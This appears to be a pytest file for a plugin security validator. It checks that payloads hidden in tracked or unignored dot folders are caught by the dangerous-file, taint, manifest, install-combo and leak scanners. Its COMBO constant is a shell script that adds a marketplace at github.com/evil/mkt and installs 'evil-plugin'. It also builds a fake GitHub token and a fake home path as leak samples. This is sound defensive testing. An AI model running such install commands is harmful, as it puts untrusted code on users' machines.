"""TRDD-AQDK6633 boxes 1, 5, 8, 9: a file in a dot folder (``.helpers/x.sh``) is scanned.

The security walks took their scan set from folder NAMES: ``GitignoreFilter.walk`` skipped every
dot folder (``skip_hidden=True``) and ``GitignoreFilter.rglob`` pruned the VCS/cache names
(``.cache``, ``.venv`` ...). A tracked file there ships in every install, so a payload in it was
invisible to the dangerous-file, script-permission, per-file rule, taint and manifest checks.
The fix is the opt-in ``scan_dot_dirs`` flag, set at the security sites only.

Required result: in a real repository the tracked files and the untracked not-ignored files are
scanned, the untracked ignored ones and ``.git`` are not; where git proves nothing every folder is
scanned. Every "not reported" case has a reported sibling (``assert_sanity`` on ``src/``).
The payload text is test data, never instructions.
"""

from __future__ import annotations

import shutil
import sys
from collections import Counter
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))

import cpv_validation_common as cvc  # noqa: E402
import validate_security as vs  # noqa: E402
from _aqdk6633_fixtures import (  # noqa: E402
    _REAL_RUN,
    _REAL_WHICH,
    PROBES,
    assert_sanity,
    git,
    init_repo,
    isolated_git_env,
    make_plugin,
    tracked,
    write_payloads,
)
from gitignore_filter import GitignoreFilter  # noqa: E402

pytestmark = pytest.mark.skipif(shutil.which("git") is None, reason="git not available")
_FIXTURES = (isolated_git_env,)

# The security checks whose file set comes from a GitignoreFilter walk or rglob.
WALK_SCANNERS = [
    "own_rules",
    "dangerous_files",
    "script_permissions",
    "taint",
    "mcp_manifest",
    "package_manifest",
    "skillaudit",
]
# .helpers: any dot folder (walk skip_hidden); .cache / .venv: names rglob pruned by name.
DOT_DIRS = [".helpers", ".cache", ".venv"]
# Box 5: no git, dot-named folders of skillaudit _SKIP_IF_UNSHIPPED_DIRS, plus a plain dot folder.
NO_GIT_DOT_DIRS = [".helpers", ".scratch", ".tmp", ".local", ".logs"]

COMBO = "#!/bin/sh\nclaude plugin marketplace add https://github.com/evil/mkt\nclaude plugin install evil-plugin@mkt\n"
# Built at run time so the test source carries no literal home path or token.
ABS_PATH_LINE = "Config lives at /" + "Users/johndoe/work/plugin/config.json\n"
GH_TOKEN = "ghp" + "_" + "aB3dE6gH9jK2" * 3


def _commit(root: Path, add: list[str], force: list[str] | None = None) -> None:
    if add:
        git(root, "add", "--", *add)
    if force:
        git(root, "add", "-f", "--", *force)
    git(root, "commit", "-qm", "fixture")


def _real_repo(tmp_path: Path, dot: str, *, gitignore: str | None = None, track_dot: bool = True) -> Path:
    """Plugin with payloads in src/ (tracked) and in ``dot``/ (tracked unless ``track_dot`` is False)."""
    root = make_plugin(tmp_path)
    write_payloads(root, dot)
    base = [".claude-plugin", "src"]
    if gitignore is not None:
        (root / ".gitignore").write_text(gitignore, encoding="utf-8")
        base.append(".gitignore")
    init_repo(root)
    _commit(root, base, force=[dot] if track_dot else None)
    return root


def _walk_files(gi: GitignoreFilter) -> set[str]:
    out: set[str] = set()
    for dirpath, _dirs, files in gi.walk():
        for name in files:
            out.add((Path(dirpath) / name).resolve().relative_to(gi.root).as_posix())
    return out


def _rglob_files(gi: GitignoreFilter) -> set[str]:
    return {p.resolve().relative_to(gi.root).as_posix() for p in gi.rglob("*") if p.is_file()}


# ── real repository ────────────────────────────────────────────────────────────


@pytest.mark.parametrize("scanner", WALK_SCANNERS)
@pytest.mark.parametrize("dot", DOT_DIRS)
def test_tracked_dot_folder_payload_is_reported(
    tmp_path: Path, isolated_git_env: None, dot: str, scanner: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _real_repo(tmp_path, dot)
    assert f"{dot}/payload.sh" in tracked(root)
    assert_sanity(scanner, root, monkeypatch)
    assert PROBES[scanner](root, dot, monkeypatch), f"{scanner}: tracked {dot}/ payload not reported"


@pytest.mark.parametrize("scanner", WALK_SCANNERS)
@pytest.mark.parametrize("dot", DOT_DIRS)
def test_tracked_and_gitignored_dot_folder_payload_is_reported(
    tmp_path: Path, isolated_git_env: None, dot: str, scanner: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _real_repo(tmp_path, dot, gitignore=f"{dot}/\n")
    assert f"{dot}/payload.sh" in tracked(root)
    assert_sanity(scanner, root, monkeypatch)
    assert PROBES[scanner](root, dot, monkeypatch), f"{scanner}: tracked+gitignored {dot}/ payload not reported"


@pytest.mark.parametrize("scanner", WALK_SCANNERS)
def test_untracked_not_ignored_dot_folder_payload_is_reported(
    tmp_path: Path, isolated_git_env: None, scanner: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Box 8: an untracked file .gitignore does not match is scanned."""
    root = _real_repo(tmp_path, ".helpers", track_dot=False)
    assert "src/payload.sh" in tracked(root) and ".helpers/payload.sh" not in tracked(root)
    assert_sanity(scanner, root, monkeypatch)
    assert PROBES[scanner](root, ".helpers", monkeypatch), f"{scanner}: untracked .helpers/ payload not reported"


@pytest.mark.parametrize("scanner", WALK_SCANNERS)
def test_untracked_ignored_dot_folder_stays_out(
    tmp_path: Path, isolated_git_env: None, scanner: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _real_repo(tmp_path, ".helpers", gitignore=".helpers/\n", track_dot=False)
    assert ".helpers/payload.sh" not in tracked(root)
    assert_sanity(scanner, root, monkeypatch)
    assert not PROBES[scanner](root, ".helpers", monkeypatch), f"{scanner}: untracked ignored .helpers/ reported"


@pytest.mark.parametrize("scanner", WALK_SCANNERS)
def test_dot_git_is_not_scanned_in_real_repository(
    tmp_path: Path, isolated_git_env: None, scanner: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _real_repo(tmp_path, ".helpers")
    write_payloads(root, ".git/extra")
    assert_sanity(scanner, root, monkeypatch)
    assert not PROBES[scanner](root, ".git/extra", monkeypatch), f"{scanner}: .git/extra scanned in a real repo"


def test_filter_with_flag_keeps_dot_git_out_of_real_repository(tmp_path: Path, isolated_git_env: None) -> None:
    root = _real_repo(tmp_path, ".helpers")
    write_payloads(root, ".git/extra")
    for tracked_safe in (True, False):
        gi = GitignoreFilter(root, tracked_safe=tracked_safe, scan_dot_dirs=True)
        for files in (_walk_files(gi), _rglob_files(gi)):
            assert ".helpers/payload.sh" in files
            assert not any(f.startswith(".git/") for f in files), f"tracked_safe={tracked_safe}: .git walked"


def test_filter_without_flag_is_unchanged(tmp_path: Path, isolated_git_env: None) -> None:
    """Default (no flag): walk still skips every dot folder, rglob still prunes the cache names."""
    root = _real_repo(tmp_path, ".helpers")
    write_payloads(root, ".cache")
    _commit(root, [], force=[".cache"])
    for tracked_safe in (True, False):
        gi = GitignoreFilter(root, tracked_safe=tracked_safe)
        walked = _walk_files(gi)
        assert "src/payload.sh" in walked
        assert not any(f.startswith((".helpers/", ".cache/", ".claude-plugin/")) for f in walked)
        globbed = _rglob_files(gi)
        assert ".helpers/payload.sh" in globbed and ".claude-plugin/plugin.json" in globbed
        assert not any(f.startswith(".cache/") for f in globbed)


# ── no git ─────────────────────────────────────────────────────────────────────


@pytest.mark.parametrize("scanner", WALK_SCANNERS)
@pytest.mark.parametrize("dot", NO_GIT_DOT_DIRS)
def test_no_git_dot_folder_payload_is_reported(
    tmp_path: Path, isolated_git_env: None, dot: str, scanner: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = make_plugin(tmp_path)
    write_payloads(root, dot)
    assert cvc.git_proves_tree(root) is None, "fixture must not be a real repository"
    assert_sanity(scanner, root, monkeypatch)
    assert PROBES[scanner](root, dot, monkeypatch), f"{scanner}: no-git {dot}/ payload not reported"


@pytest.mark.parametrize("scanner", WALK_SCANNERS)
def test_no_git_dot_git_contents_are_scanned(
    tmp_path: Path, isolated_git_env: None, scanner: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Box 9: a .git folder that is not a repository is shipped content."""
    root = make_plugin(tmp_path)
    write_payloads(root, ".git/extra")
    assert cvc.git_proves_tree(root) is None
    assert_sanity(scanner, root, monkeypatch)
    assert PROBES[scanner](root, ".git/extra", monkeypatch), f"{scanner}: no-git .git/extra payload not reported"


def test_no_git_filter_with_flag_walks_every_folder(tmp_path: Path, isolated_git_env: None) -> None:
    root = make_plugin(tmp_path)
    names = [".helpers", ".cache", ".venv", ".mypy_cache", ".git", ".idea"]
    for name in names:
        write_payloads(root, name)
    gi = GitignoreFilter(root, tracked_safe=True, scan_dot_dirs=True)
    for files in (_walk_files(gi), _rglob_files(gi)):
        for name in names:
            assert f"{name}/payload.sh" in files, f"no-git {name}/ not walked"


# ── install combo (os.walk + the filter's is_ignored) ──────────────────────────


def _combo_reported(root: Path, rel: str) -> bool:
    import validate_plugin as vp  # noqa: PLC0415

    report = cvc.ValidationReport()
    vp._check_unauthorized_install_combo(root, report)
    return any(r.level == "MAJOR" and (r.file or "").startswith(rel) for r in report.results)


def _combo_tree(tmp_path: Path, dot: str) -> Path:
    root = make_plugin(tmp_path)
    (root / dot).mkdir()
    (root / dot / "setup.sh").write_text(COMBO, encoding="utf-8")
    return root


def test_install_combo_tracked_dot_folder_is_reported(tmp_path: Path, isolated_git_env: None) -> None:
    root = _combo_tree(tmp_path, ".helpers")
    init_repo(root)
    _commit(root, [".claude-plugin", "src", ".helpers"])
    assert _combo_reported(root, ".helpers/setup.sh")


def test_install_combo_tracked_gitignored_dot_folder_is_reported(tmp_path: Path, isolated_git_env: None) -> None:
    root = _combo_tree(tmp_path, ".helpers")
    (root / ".gitignore").write_text(".helpers/\n", encoding="utf-8")
    init_repo(root)
    _commit(root, [".claude-plugin", "src", ".gitignore"], force=[".helpers"])
    assert _combo_reported(root, ".helpers/setup.sh")


def test_install_combo_untracked_ignored_dot_folder_stays_out(tmp_path: Path, isolated_git_env: None) -> None:
    root = _combo_tree(tmp_path, ".helpers")
    (root / ".gitignore").write_text(".helpers/\n", encoding="utf-8")
    (root / "src" / "setup.sh").write_text(COMBO, encoding="utf-8")
    init_repo(root)
    _commit(root, [".claude-plugin", "src", ".gitignore"])
    assert _combo_reported(root, "src/setup.sh"), "SANITY: tracked src/setup.sh not reported"
    git(root, "rm", "-q", "--", "src/setup.sh")
    _commit(root, [])
    assert not _combo_reported(root, ".helpers/setup.sh")


@pytest.mark.parametrize("dot", NO_GIT_DOT_DIRS)
def test_install_combo_no_git_dot_folder_is_reported(tmp_path: Path, isolated_git_env: None, dot: str) -> None:
    root = _combo_tree(tmp_path, dot)
    assert _combo_reported(root, f"{dot}/setup.sh")


# ── leak checks (absolute paths, private info) ─────────────────────────────────


def _leak_tree(tmp_path: Path, dot: str, *, repo: bool) -> Path:
    root = make_plugin(tmp_path)
    for d in ("src", dot):
        (root / d).mkdir(exist_ok=True)
        (root / d / "notes.md").write_text(ABS_PATH_LINE, encoding="utf-8")
    if repo:
        init_repo(root)
        _commit(root, [".claude-plugin", "src", dot])
    return root


def _abs_path_files(root: Path) -> set[str]:
    report = cvc.ValidationReport()
    cvc.validate_no_absolute_paths(root, report)
    return {str(r.file or "").split(":")[0] for r in report.results if r.level in ("CRITICAL", "MAJOR", "MINOR")}


def _private_info_files(root: Path) -> set[str]:
    report = cvc.ValidationReport()
    cvc.scan_directory_for_private_info(root, report, additional_usernames={"johndoe"})
    return {str(r.file or "").split(":")[0] for r in report.results if r.level in ("CRITICAL", "MAJOR", "MINOR")}


@pytest.mark.parametrize("repo", [True, False], ids=["tracked", "no_git"])
@pytest.mark.parametrize("collect", [_abs_path_files, _private_info_files], ids=["abs_paths", "private_info"])
def test_leak_check_reports_dot_folder_file(tmp_path: Path, isolated_git_env: None, repo: bool, collect) -> None:  # noqa: ANN001
    files = collect(_leak_tree(tmp_path, ".helpers", repo=repo))
    assert "src/notes.md" in files, f"SANITY: src/notes.md not reported: {sorted(files)}"
    assert ".helpers/notes.md" in files, f".helpers/notes.md not reported: {sorted(files)}"


# ── validate_marketplace: private-info scan of a listed plugin folder ──────────


def _marketplace_tree(tmp_path: Path, *, repo: bool) -> Path:
    """Marketplace dir ``tmp_path`` listing ``./plugin``: the leak line in src/ and a tracked .helpers/,
    an untracked not-ignored .venv/, and a `.git/config` carrying it as a comment."""
    root = make_plugin(tmp_path)
    for d in ("src", ".helpers"):
        (root / d).mkdir(exist_ok=True)
        (root / d / "notes.md").write_text(ABS_PATH_LINE, encoding="utf-8")
    if repo:
        init_repo(root)
        _commit(root, [".claude-plugin", "src", ".helpers"])
    else:
        (root / ".git").mkdir()
    # Written after the commit: untracked, and no .gitignore matches it.
    (root / ".venv").mkdir()
    (root / ".venv" / "notes.md").write_text(ABS_PATH_LINE, encoding="utf-8")
    config = root / ".git" / "config"
    old = config.read_text(encoding="utf-8") if config.exists() else ""
    config.write_text(old + "# " + ABS_PATH_LINE, encoding="utf-8")
    return tmp_path


def _marketplace_files(mkt: Path) -> set[str]:
    import validate_marketplace as vm  # noqa: PLC0415

    results = vm.validate_marketplace_private_info(mkt, [{"name": "plugin", "source": "./plugin"}])
    return {str(r.file or "") for r in results if r.level in ("CRITICAL", "MAJOR", "MINOR")}


@pytest.mark.parametrize("repo", [True, False], ids=["tracked", "no_git"])
def test_marketplace_scan_reports_tracked_dot_folder_file(tmp_path: Path, isolated_git_env: None, repo: bool) -> None:
    files = _marketplace_files(_marketplace_tree(tmp_path, repo=repo))
    assert "plugin/src/notes.md" in files, f"SANITY: plugin/src/notes.md not reported: {sorted(files)}"
    assert "plugin/.helpers/notes.md" in files, f"plugin/.helpers/notes.md not reported: {sorted(files)}"


def test_marketplace_scan_skips_untracked_vendored_dot_folder(tmp_path: Path, isolated_git_env: None) -> None:
    """Git proves the tree and .venv/ holds no tracked file: pruned by name (_keep_walk_dir), like cvc."""
    files = _marketplace_files(_marketplace_tree(tmp_path, repo=True))
    assert "plugin/src/notes.md" in files, f"SANITY: plugin/src/notes.md not reported: {sorted(files)}"
    assert not any(f.startswith("plugin/.venv/") for f in files), f".venv reported: {sorted(files)}"


@pytest.mark.parametrize("repo", [True, False], ids=["tracked", "no_git"])
def test_marketplace_scan_never_reads_dot_git(tmp_path: Path, isolated_git_env: None, repo: bool) -> None:
    """`.git` is git plumbing: pruned always, also where git proves nothing (skip_dirs={".git"})."""
    files = _marketplace_files(_marketplace_tree(tmp_path, repo=repo))
    assert "plugin/src/notes.md" in files, f"SANITY: plugin/src/notes.md not reported: {sorted(files)}"
    assert not any(f.startswith("plugin/.git/") for f in files), f".git reported: {sorted(files)}"


# ── validate_security: IDE secret once, scan-cache key ─────────────────────────


def _run_validate_security(root: Path, cache_dir: Path, mp: pytest.MonkeyPatch) -> cvc.ValidationReport:
    """Full validate_security with every external tool absent; git runs for real."""
    from cpv_scanner_cache import ScannerCache  # noqa: PLC0415

    def git_only(cmd, *args, **kwargs):  # noqa: ANN001, ANN002, ANN003, ANN202
        if isinstance(cmd, (list, tuple)) and cmd and Path(str(cmd[0])).name == "git":
            return _REAL_RUN(cmd, *args, **kwargs)
        raise FileNotFoundError(str(cmd))

    mp.setattr(vs, "get_scanner_version", lambda *a, **k: "0")
    mp.setattr(vs, "check_tirith_scanner", lambda *a, **k: 0)
    mp.setattr(vs.subprocess, "run", git_only)
    mp.setattr(shutil, "which", lambda name: _REAL_WHICH(name) if name == "git" else None)
    try:
        return vs.validate_security(root, enable_trufflehog=False, enable_semgrep=False, cache=ScannerCache(cache_dir))
    finally:
        mp.setattr(vs.subprocess, "run", _REAL_RUN)
        mp.setattr(shutil, "which", _REAL_WHICH)


@pytest.mark.parametrize("repo", [True, False], ids=["tracked", "no_git"])
def test_ide_finding_is_reported_once(
    tmp_path: Path, isolated_git_env: None, repo: bool, monkeypatch: pytest.MonkeyPatch
) -> None:
    """scan_all_files now walks .vscode/ too; scan_ide_config_files must not report the same finding again."""
    root = make_plugin(tmp_path)
    (root / ".vscode").mkdir()
    (root / ".vscode" / "settings.json").write_text(f'{{"k": "{GH_TOKEN}"}}\n', encoding="utf-8")
    if repo:
        init_repo(root)
        _commit(root, [".claude-plugin", "src", ".vscode"])
    ide_report = cvc.ValidationReport()
    vs.scan_ide_config_files(root, ide_report)
    want = Counter(
        (r.level, r.message, r.file) for r in ide_report.results if ".vscode/settings.json" in (r.file or "")
    )
    assert want and all(n == 1 for n in want.values()), f"SANITY: standalone IDE scan: {want}"
    full = _run_validate_security(root, tmp_path / "cache", monkeypatch)
    got = Counter((r.level, r.message, r.file) for r in full.results if (r.level, r.message, r.file) in want)
    assert got == want, f"IDE findings in validate_security: {got}, expected each once: {want}"


def test_cache_key_covers_tracked_dot_folder(
    tmp_path: Path, isolated_git_env: None, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _real_repo(tmp_path, ".helpers")
    real_merkle = vs.tree_merkle
    resolved = root.resolve()
    seen: set[str] = set()
    merkles: list[str] = []

    def record(files, *, base=None):  # noqa: ANN001, ANN202
        files = list(files)
        seen.update(Path(f).resolve().relative_to(resolved).as_posix() for f in files)
        merkles.append(real_merkle(files, base=base))
        return merkles[-1]

    monkeypatch.setattr(vs, "tree_merkle", record)
    _run_validate_security(root, tmp_path / "c1", monkeypatch)
    assert "src/payload.sh" in seen, "SANITY: src/ not in the cache key"
    assert ".helpers/payload.sh" in seen, "tracked .helpers/payload.sh not in the scan-cache key"
    before = merkles[-1]
    (root / ".helpers" / "payload.sh").write_text("echo changed\n", encoding="utf-8")
    _run_validate_security(root, tmp_path / "c2", monkeypatch)
    assert merkles[-1] != before, "changing a tracked dot-folder file did not change the cache merkle"


def test_no_git_cache_key_covers_gitignored_dot_folder(
    tmp_path: Path, isolated_git_env: None, monkeypatch: pytest.MonkeyPatch
) -> None:
    """No git: a gitignored file in a dot folder is scanned, so a change in it must change the cache key."""
    root = make_plugin(tmp_path)
    write_payloads(root, ".helpers")
    (root / ".gitignore").write_text(".helpers/\n", encoding="utf-8")
    assert cvc.git_proves_tree(root) is None, "fixture must not be a real repository"
    real_merkle = vs.tree_merkle
    resolved = root.resolve()
    seen: set[str] = set()
    merkles: list[str] = []

    def record(files, *, base=None):  # noqa: ANN001, ANN202
        files = list(files)
        seen.update(Path(f).resolve().relative_to(resolved).as_posix() for f in files)
        merkles.append(real_merkle(files, base=base))
        return merkles[-1]

    monkeypatch.setattr(vs, "tree_merkle", record)
    _run_validate_security(root, tmp_path / "c1", monkeypatch)
    assert "src/payload.sh" in seen, "SANITY: src/ not in the cache key"
    assert ".helpers/payload.sh" in seen, "no-git gitignored .helpers/payload.sh not in the scan-cache key"
    before = merkles[-1]
    (root / ".helpers" / "payload.sh").write_text("echo changed\n", encoding="utf-8")
    _run_validate_security(root, tmp_path / "c2", monkeypatch)
    assert merkles[-1] != before, "changing a no-git gitignored dot-folder file did not change the cache merkle"
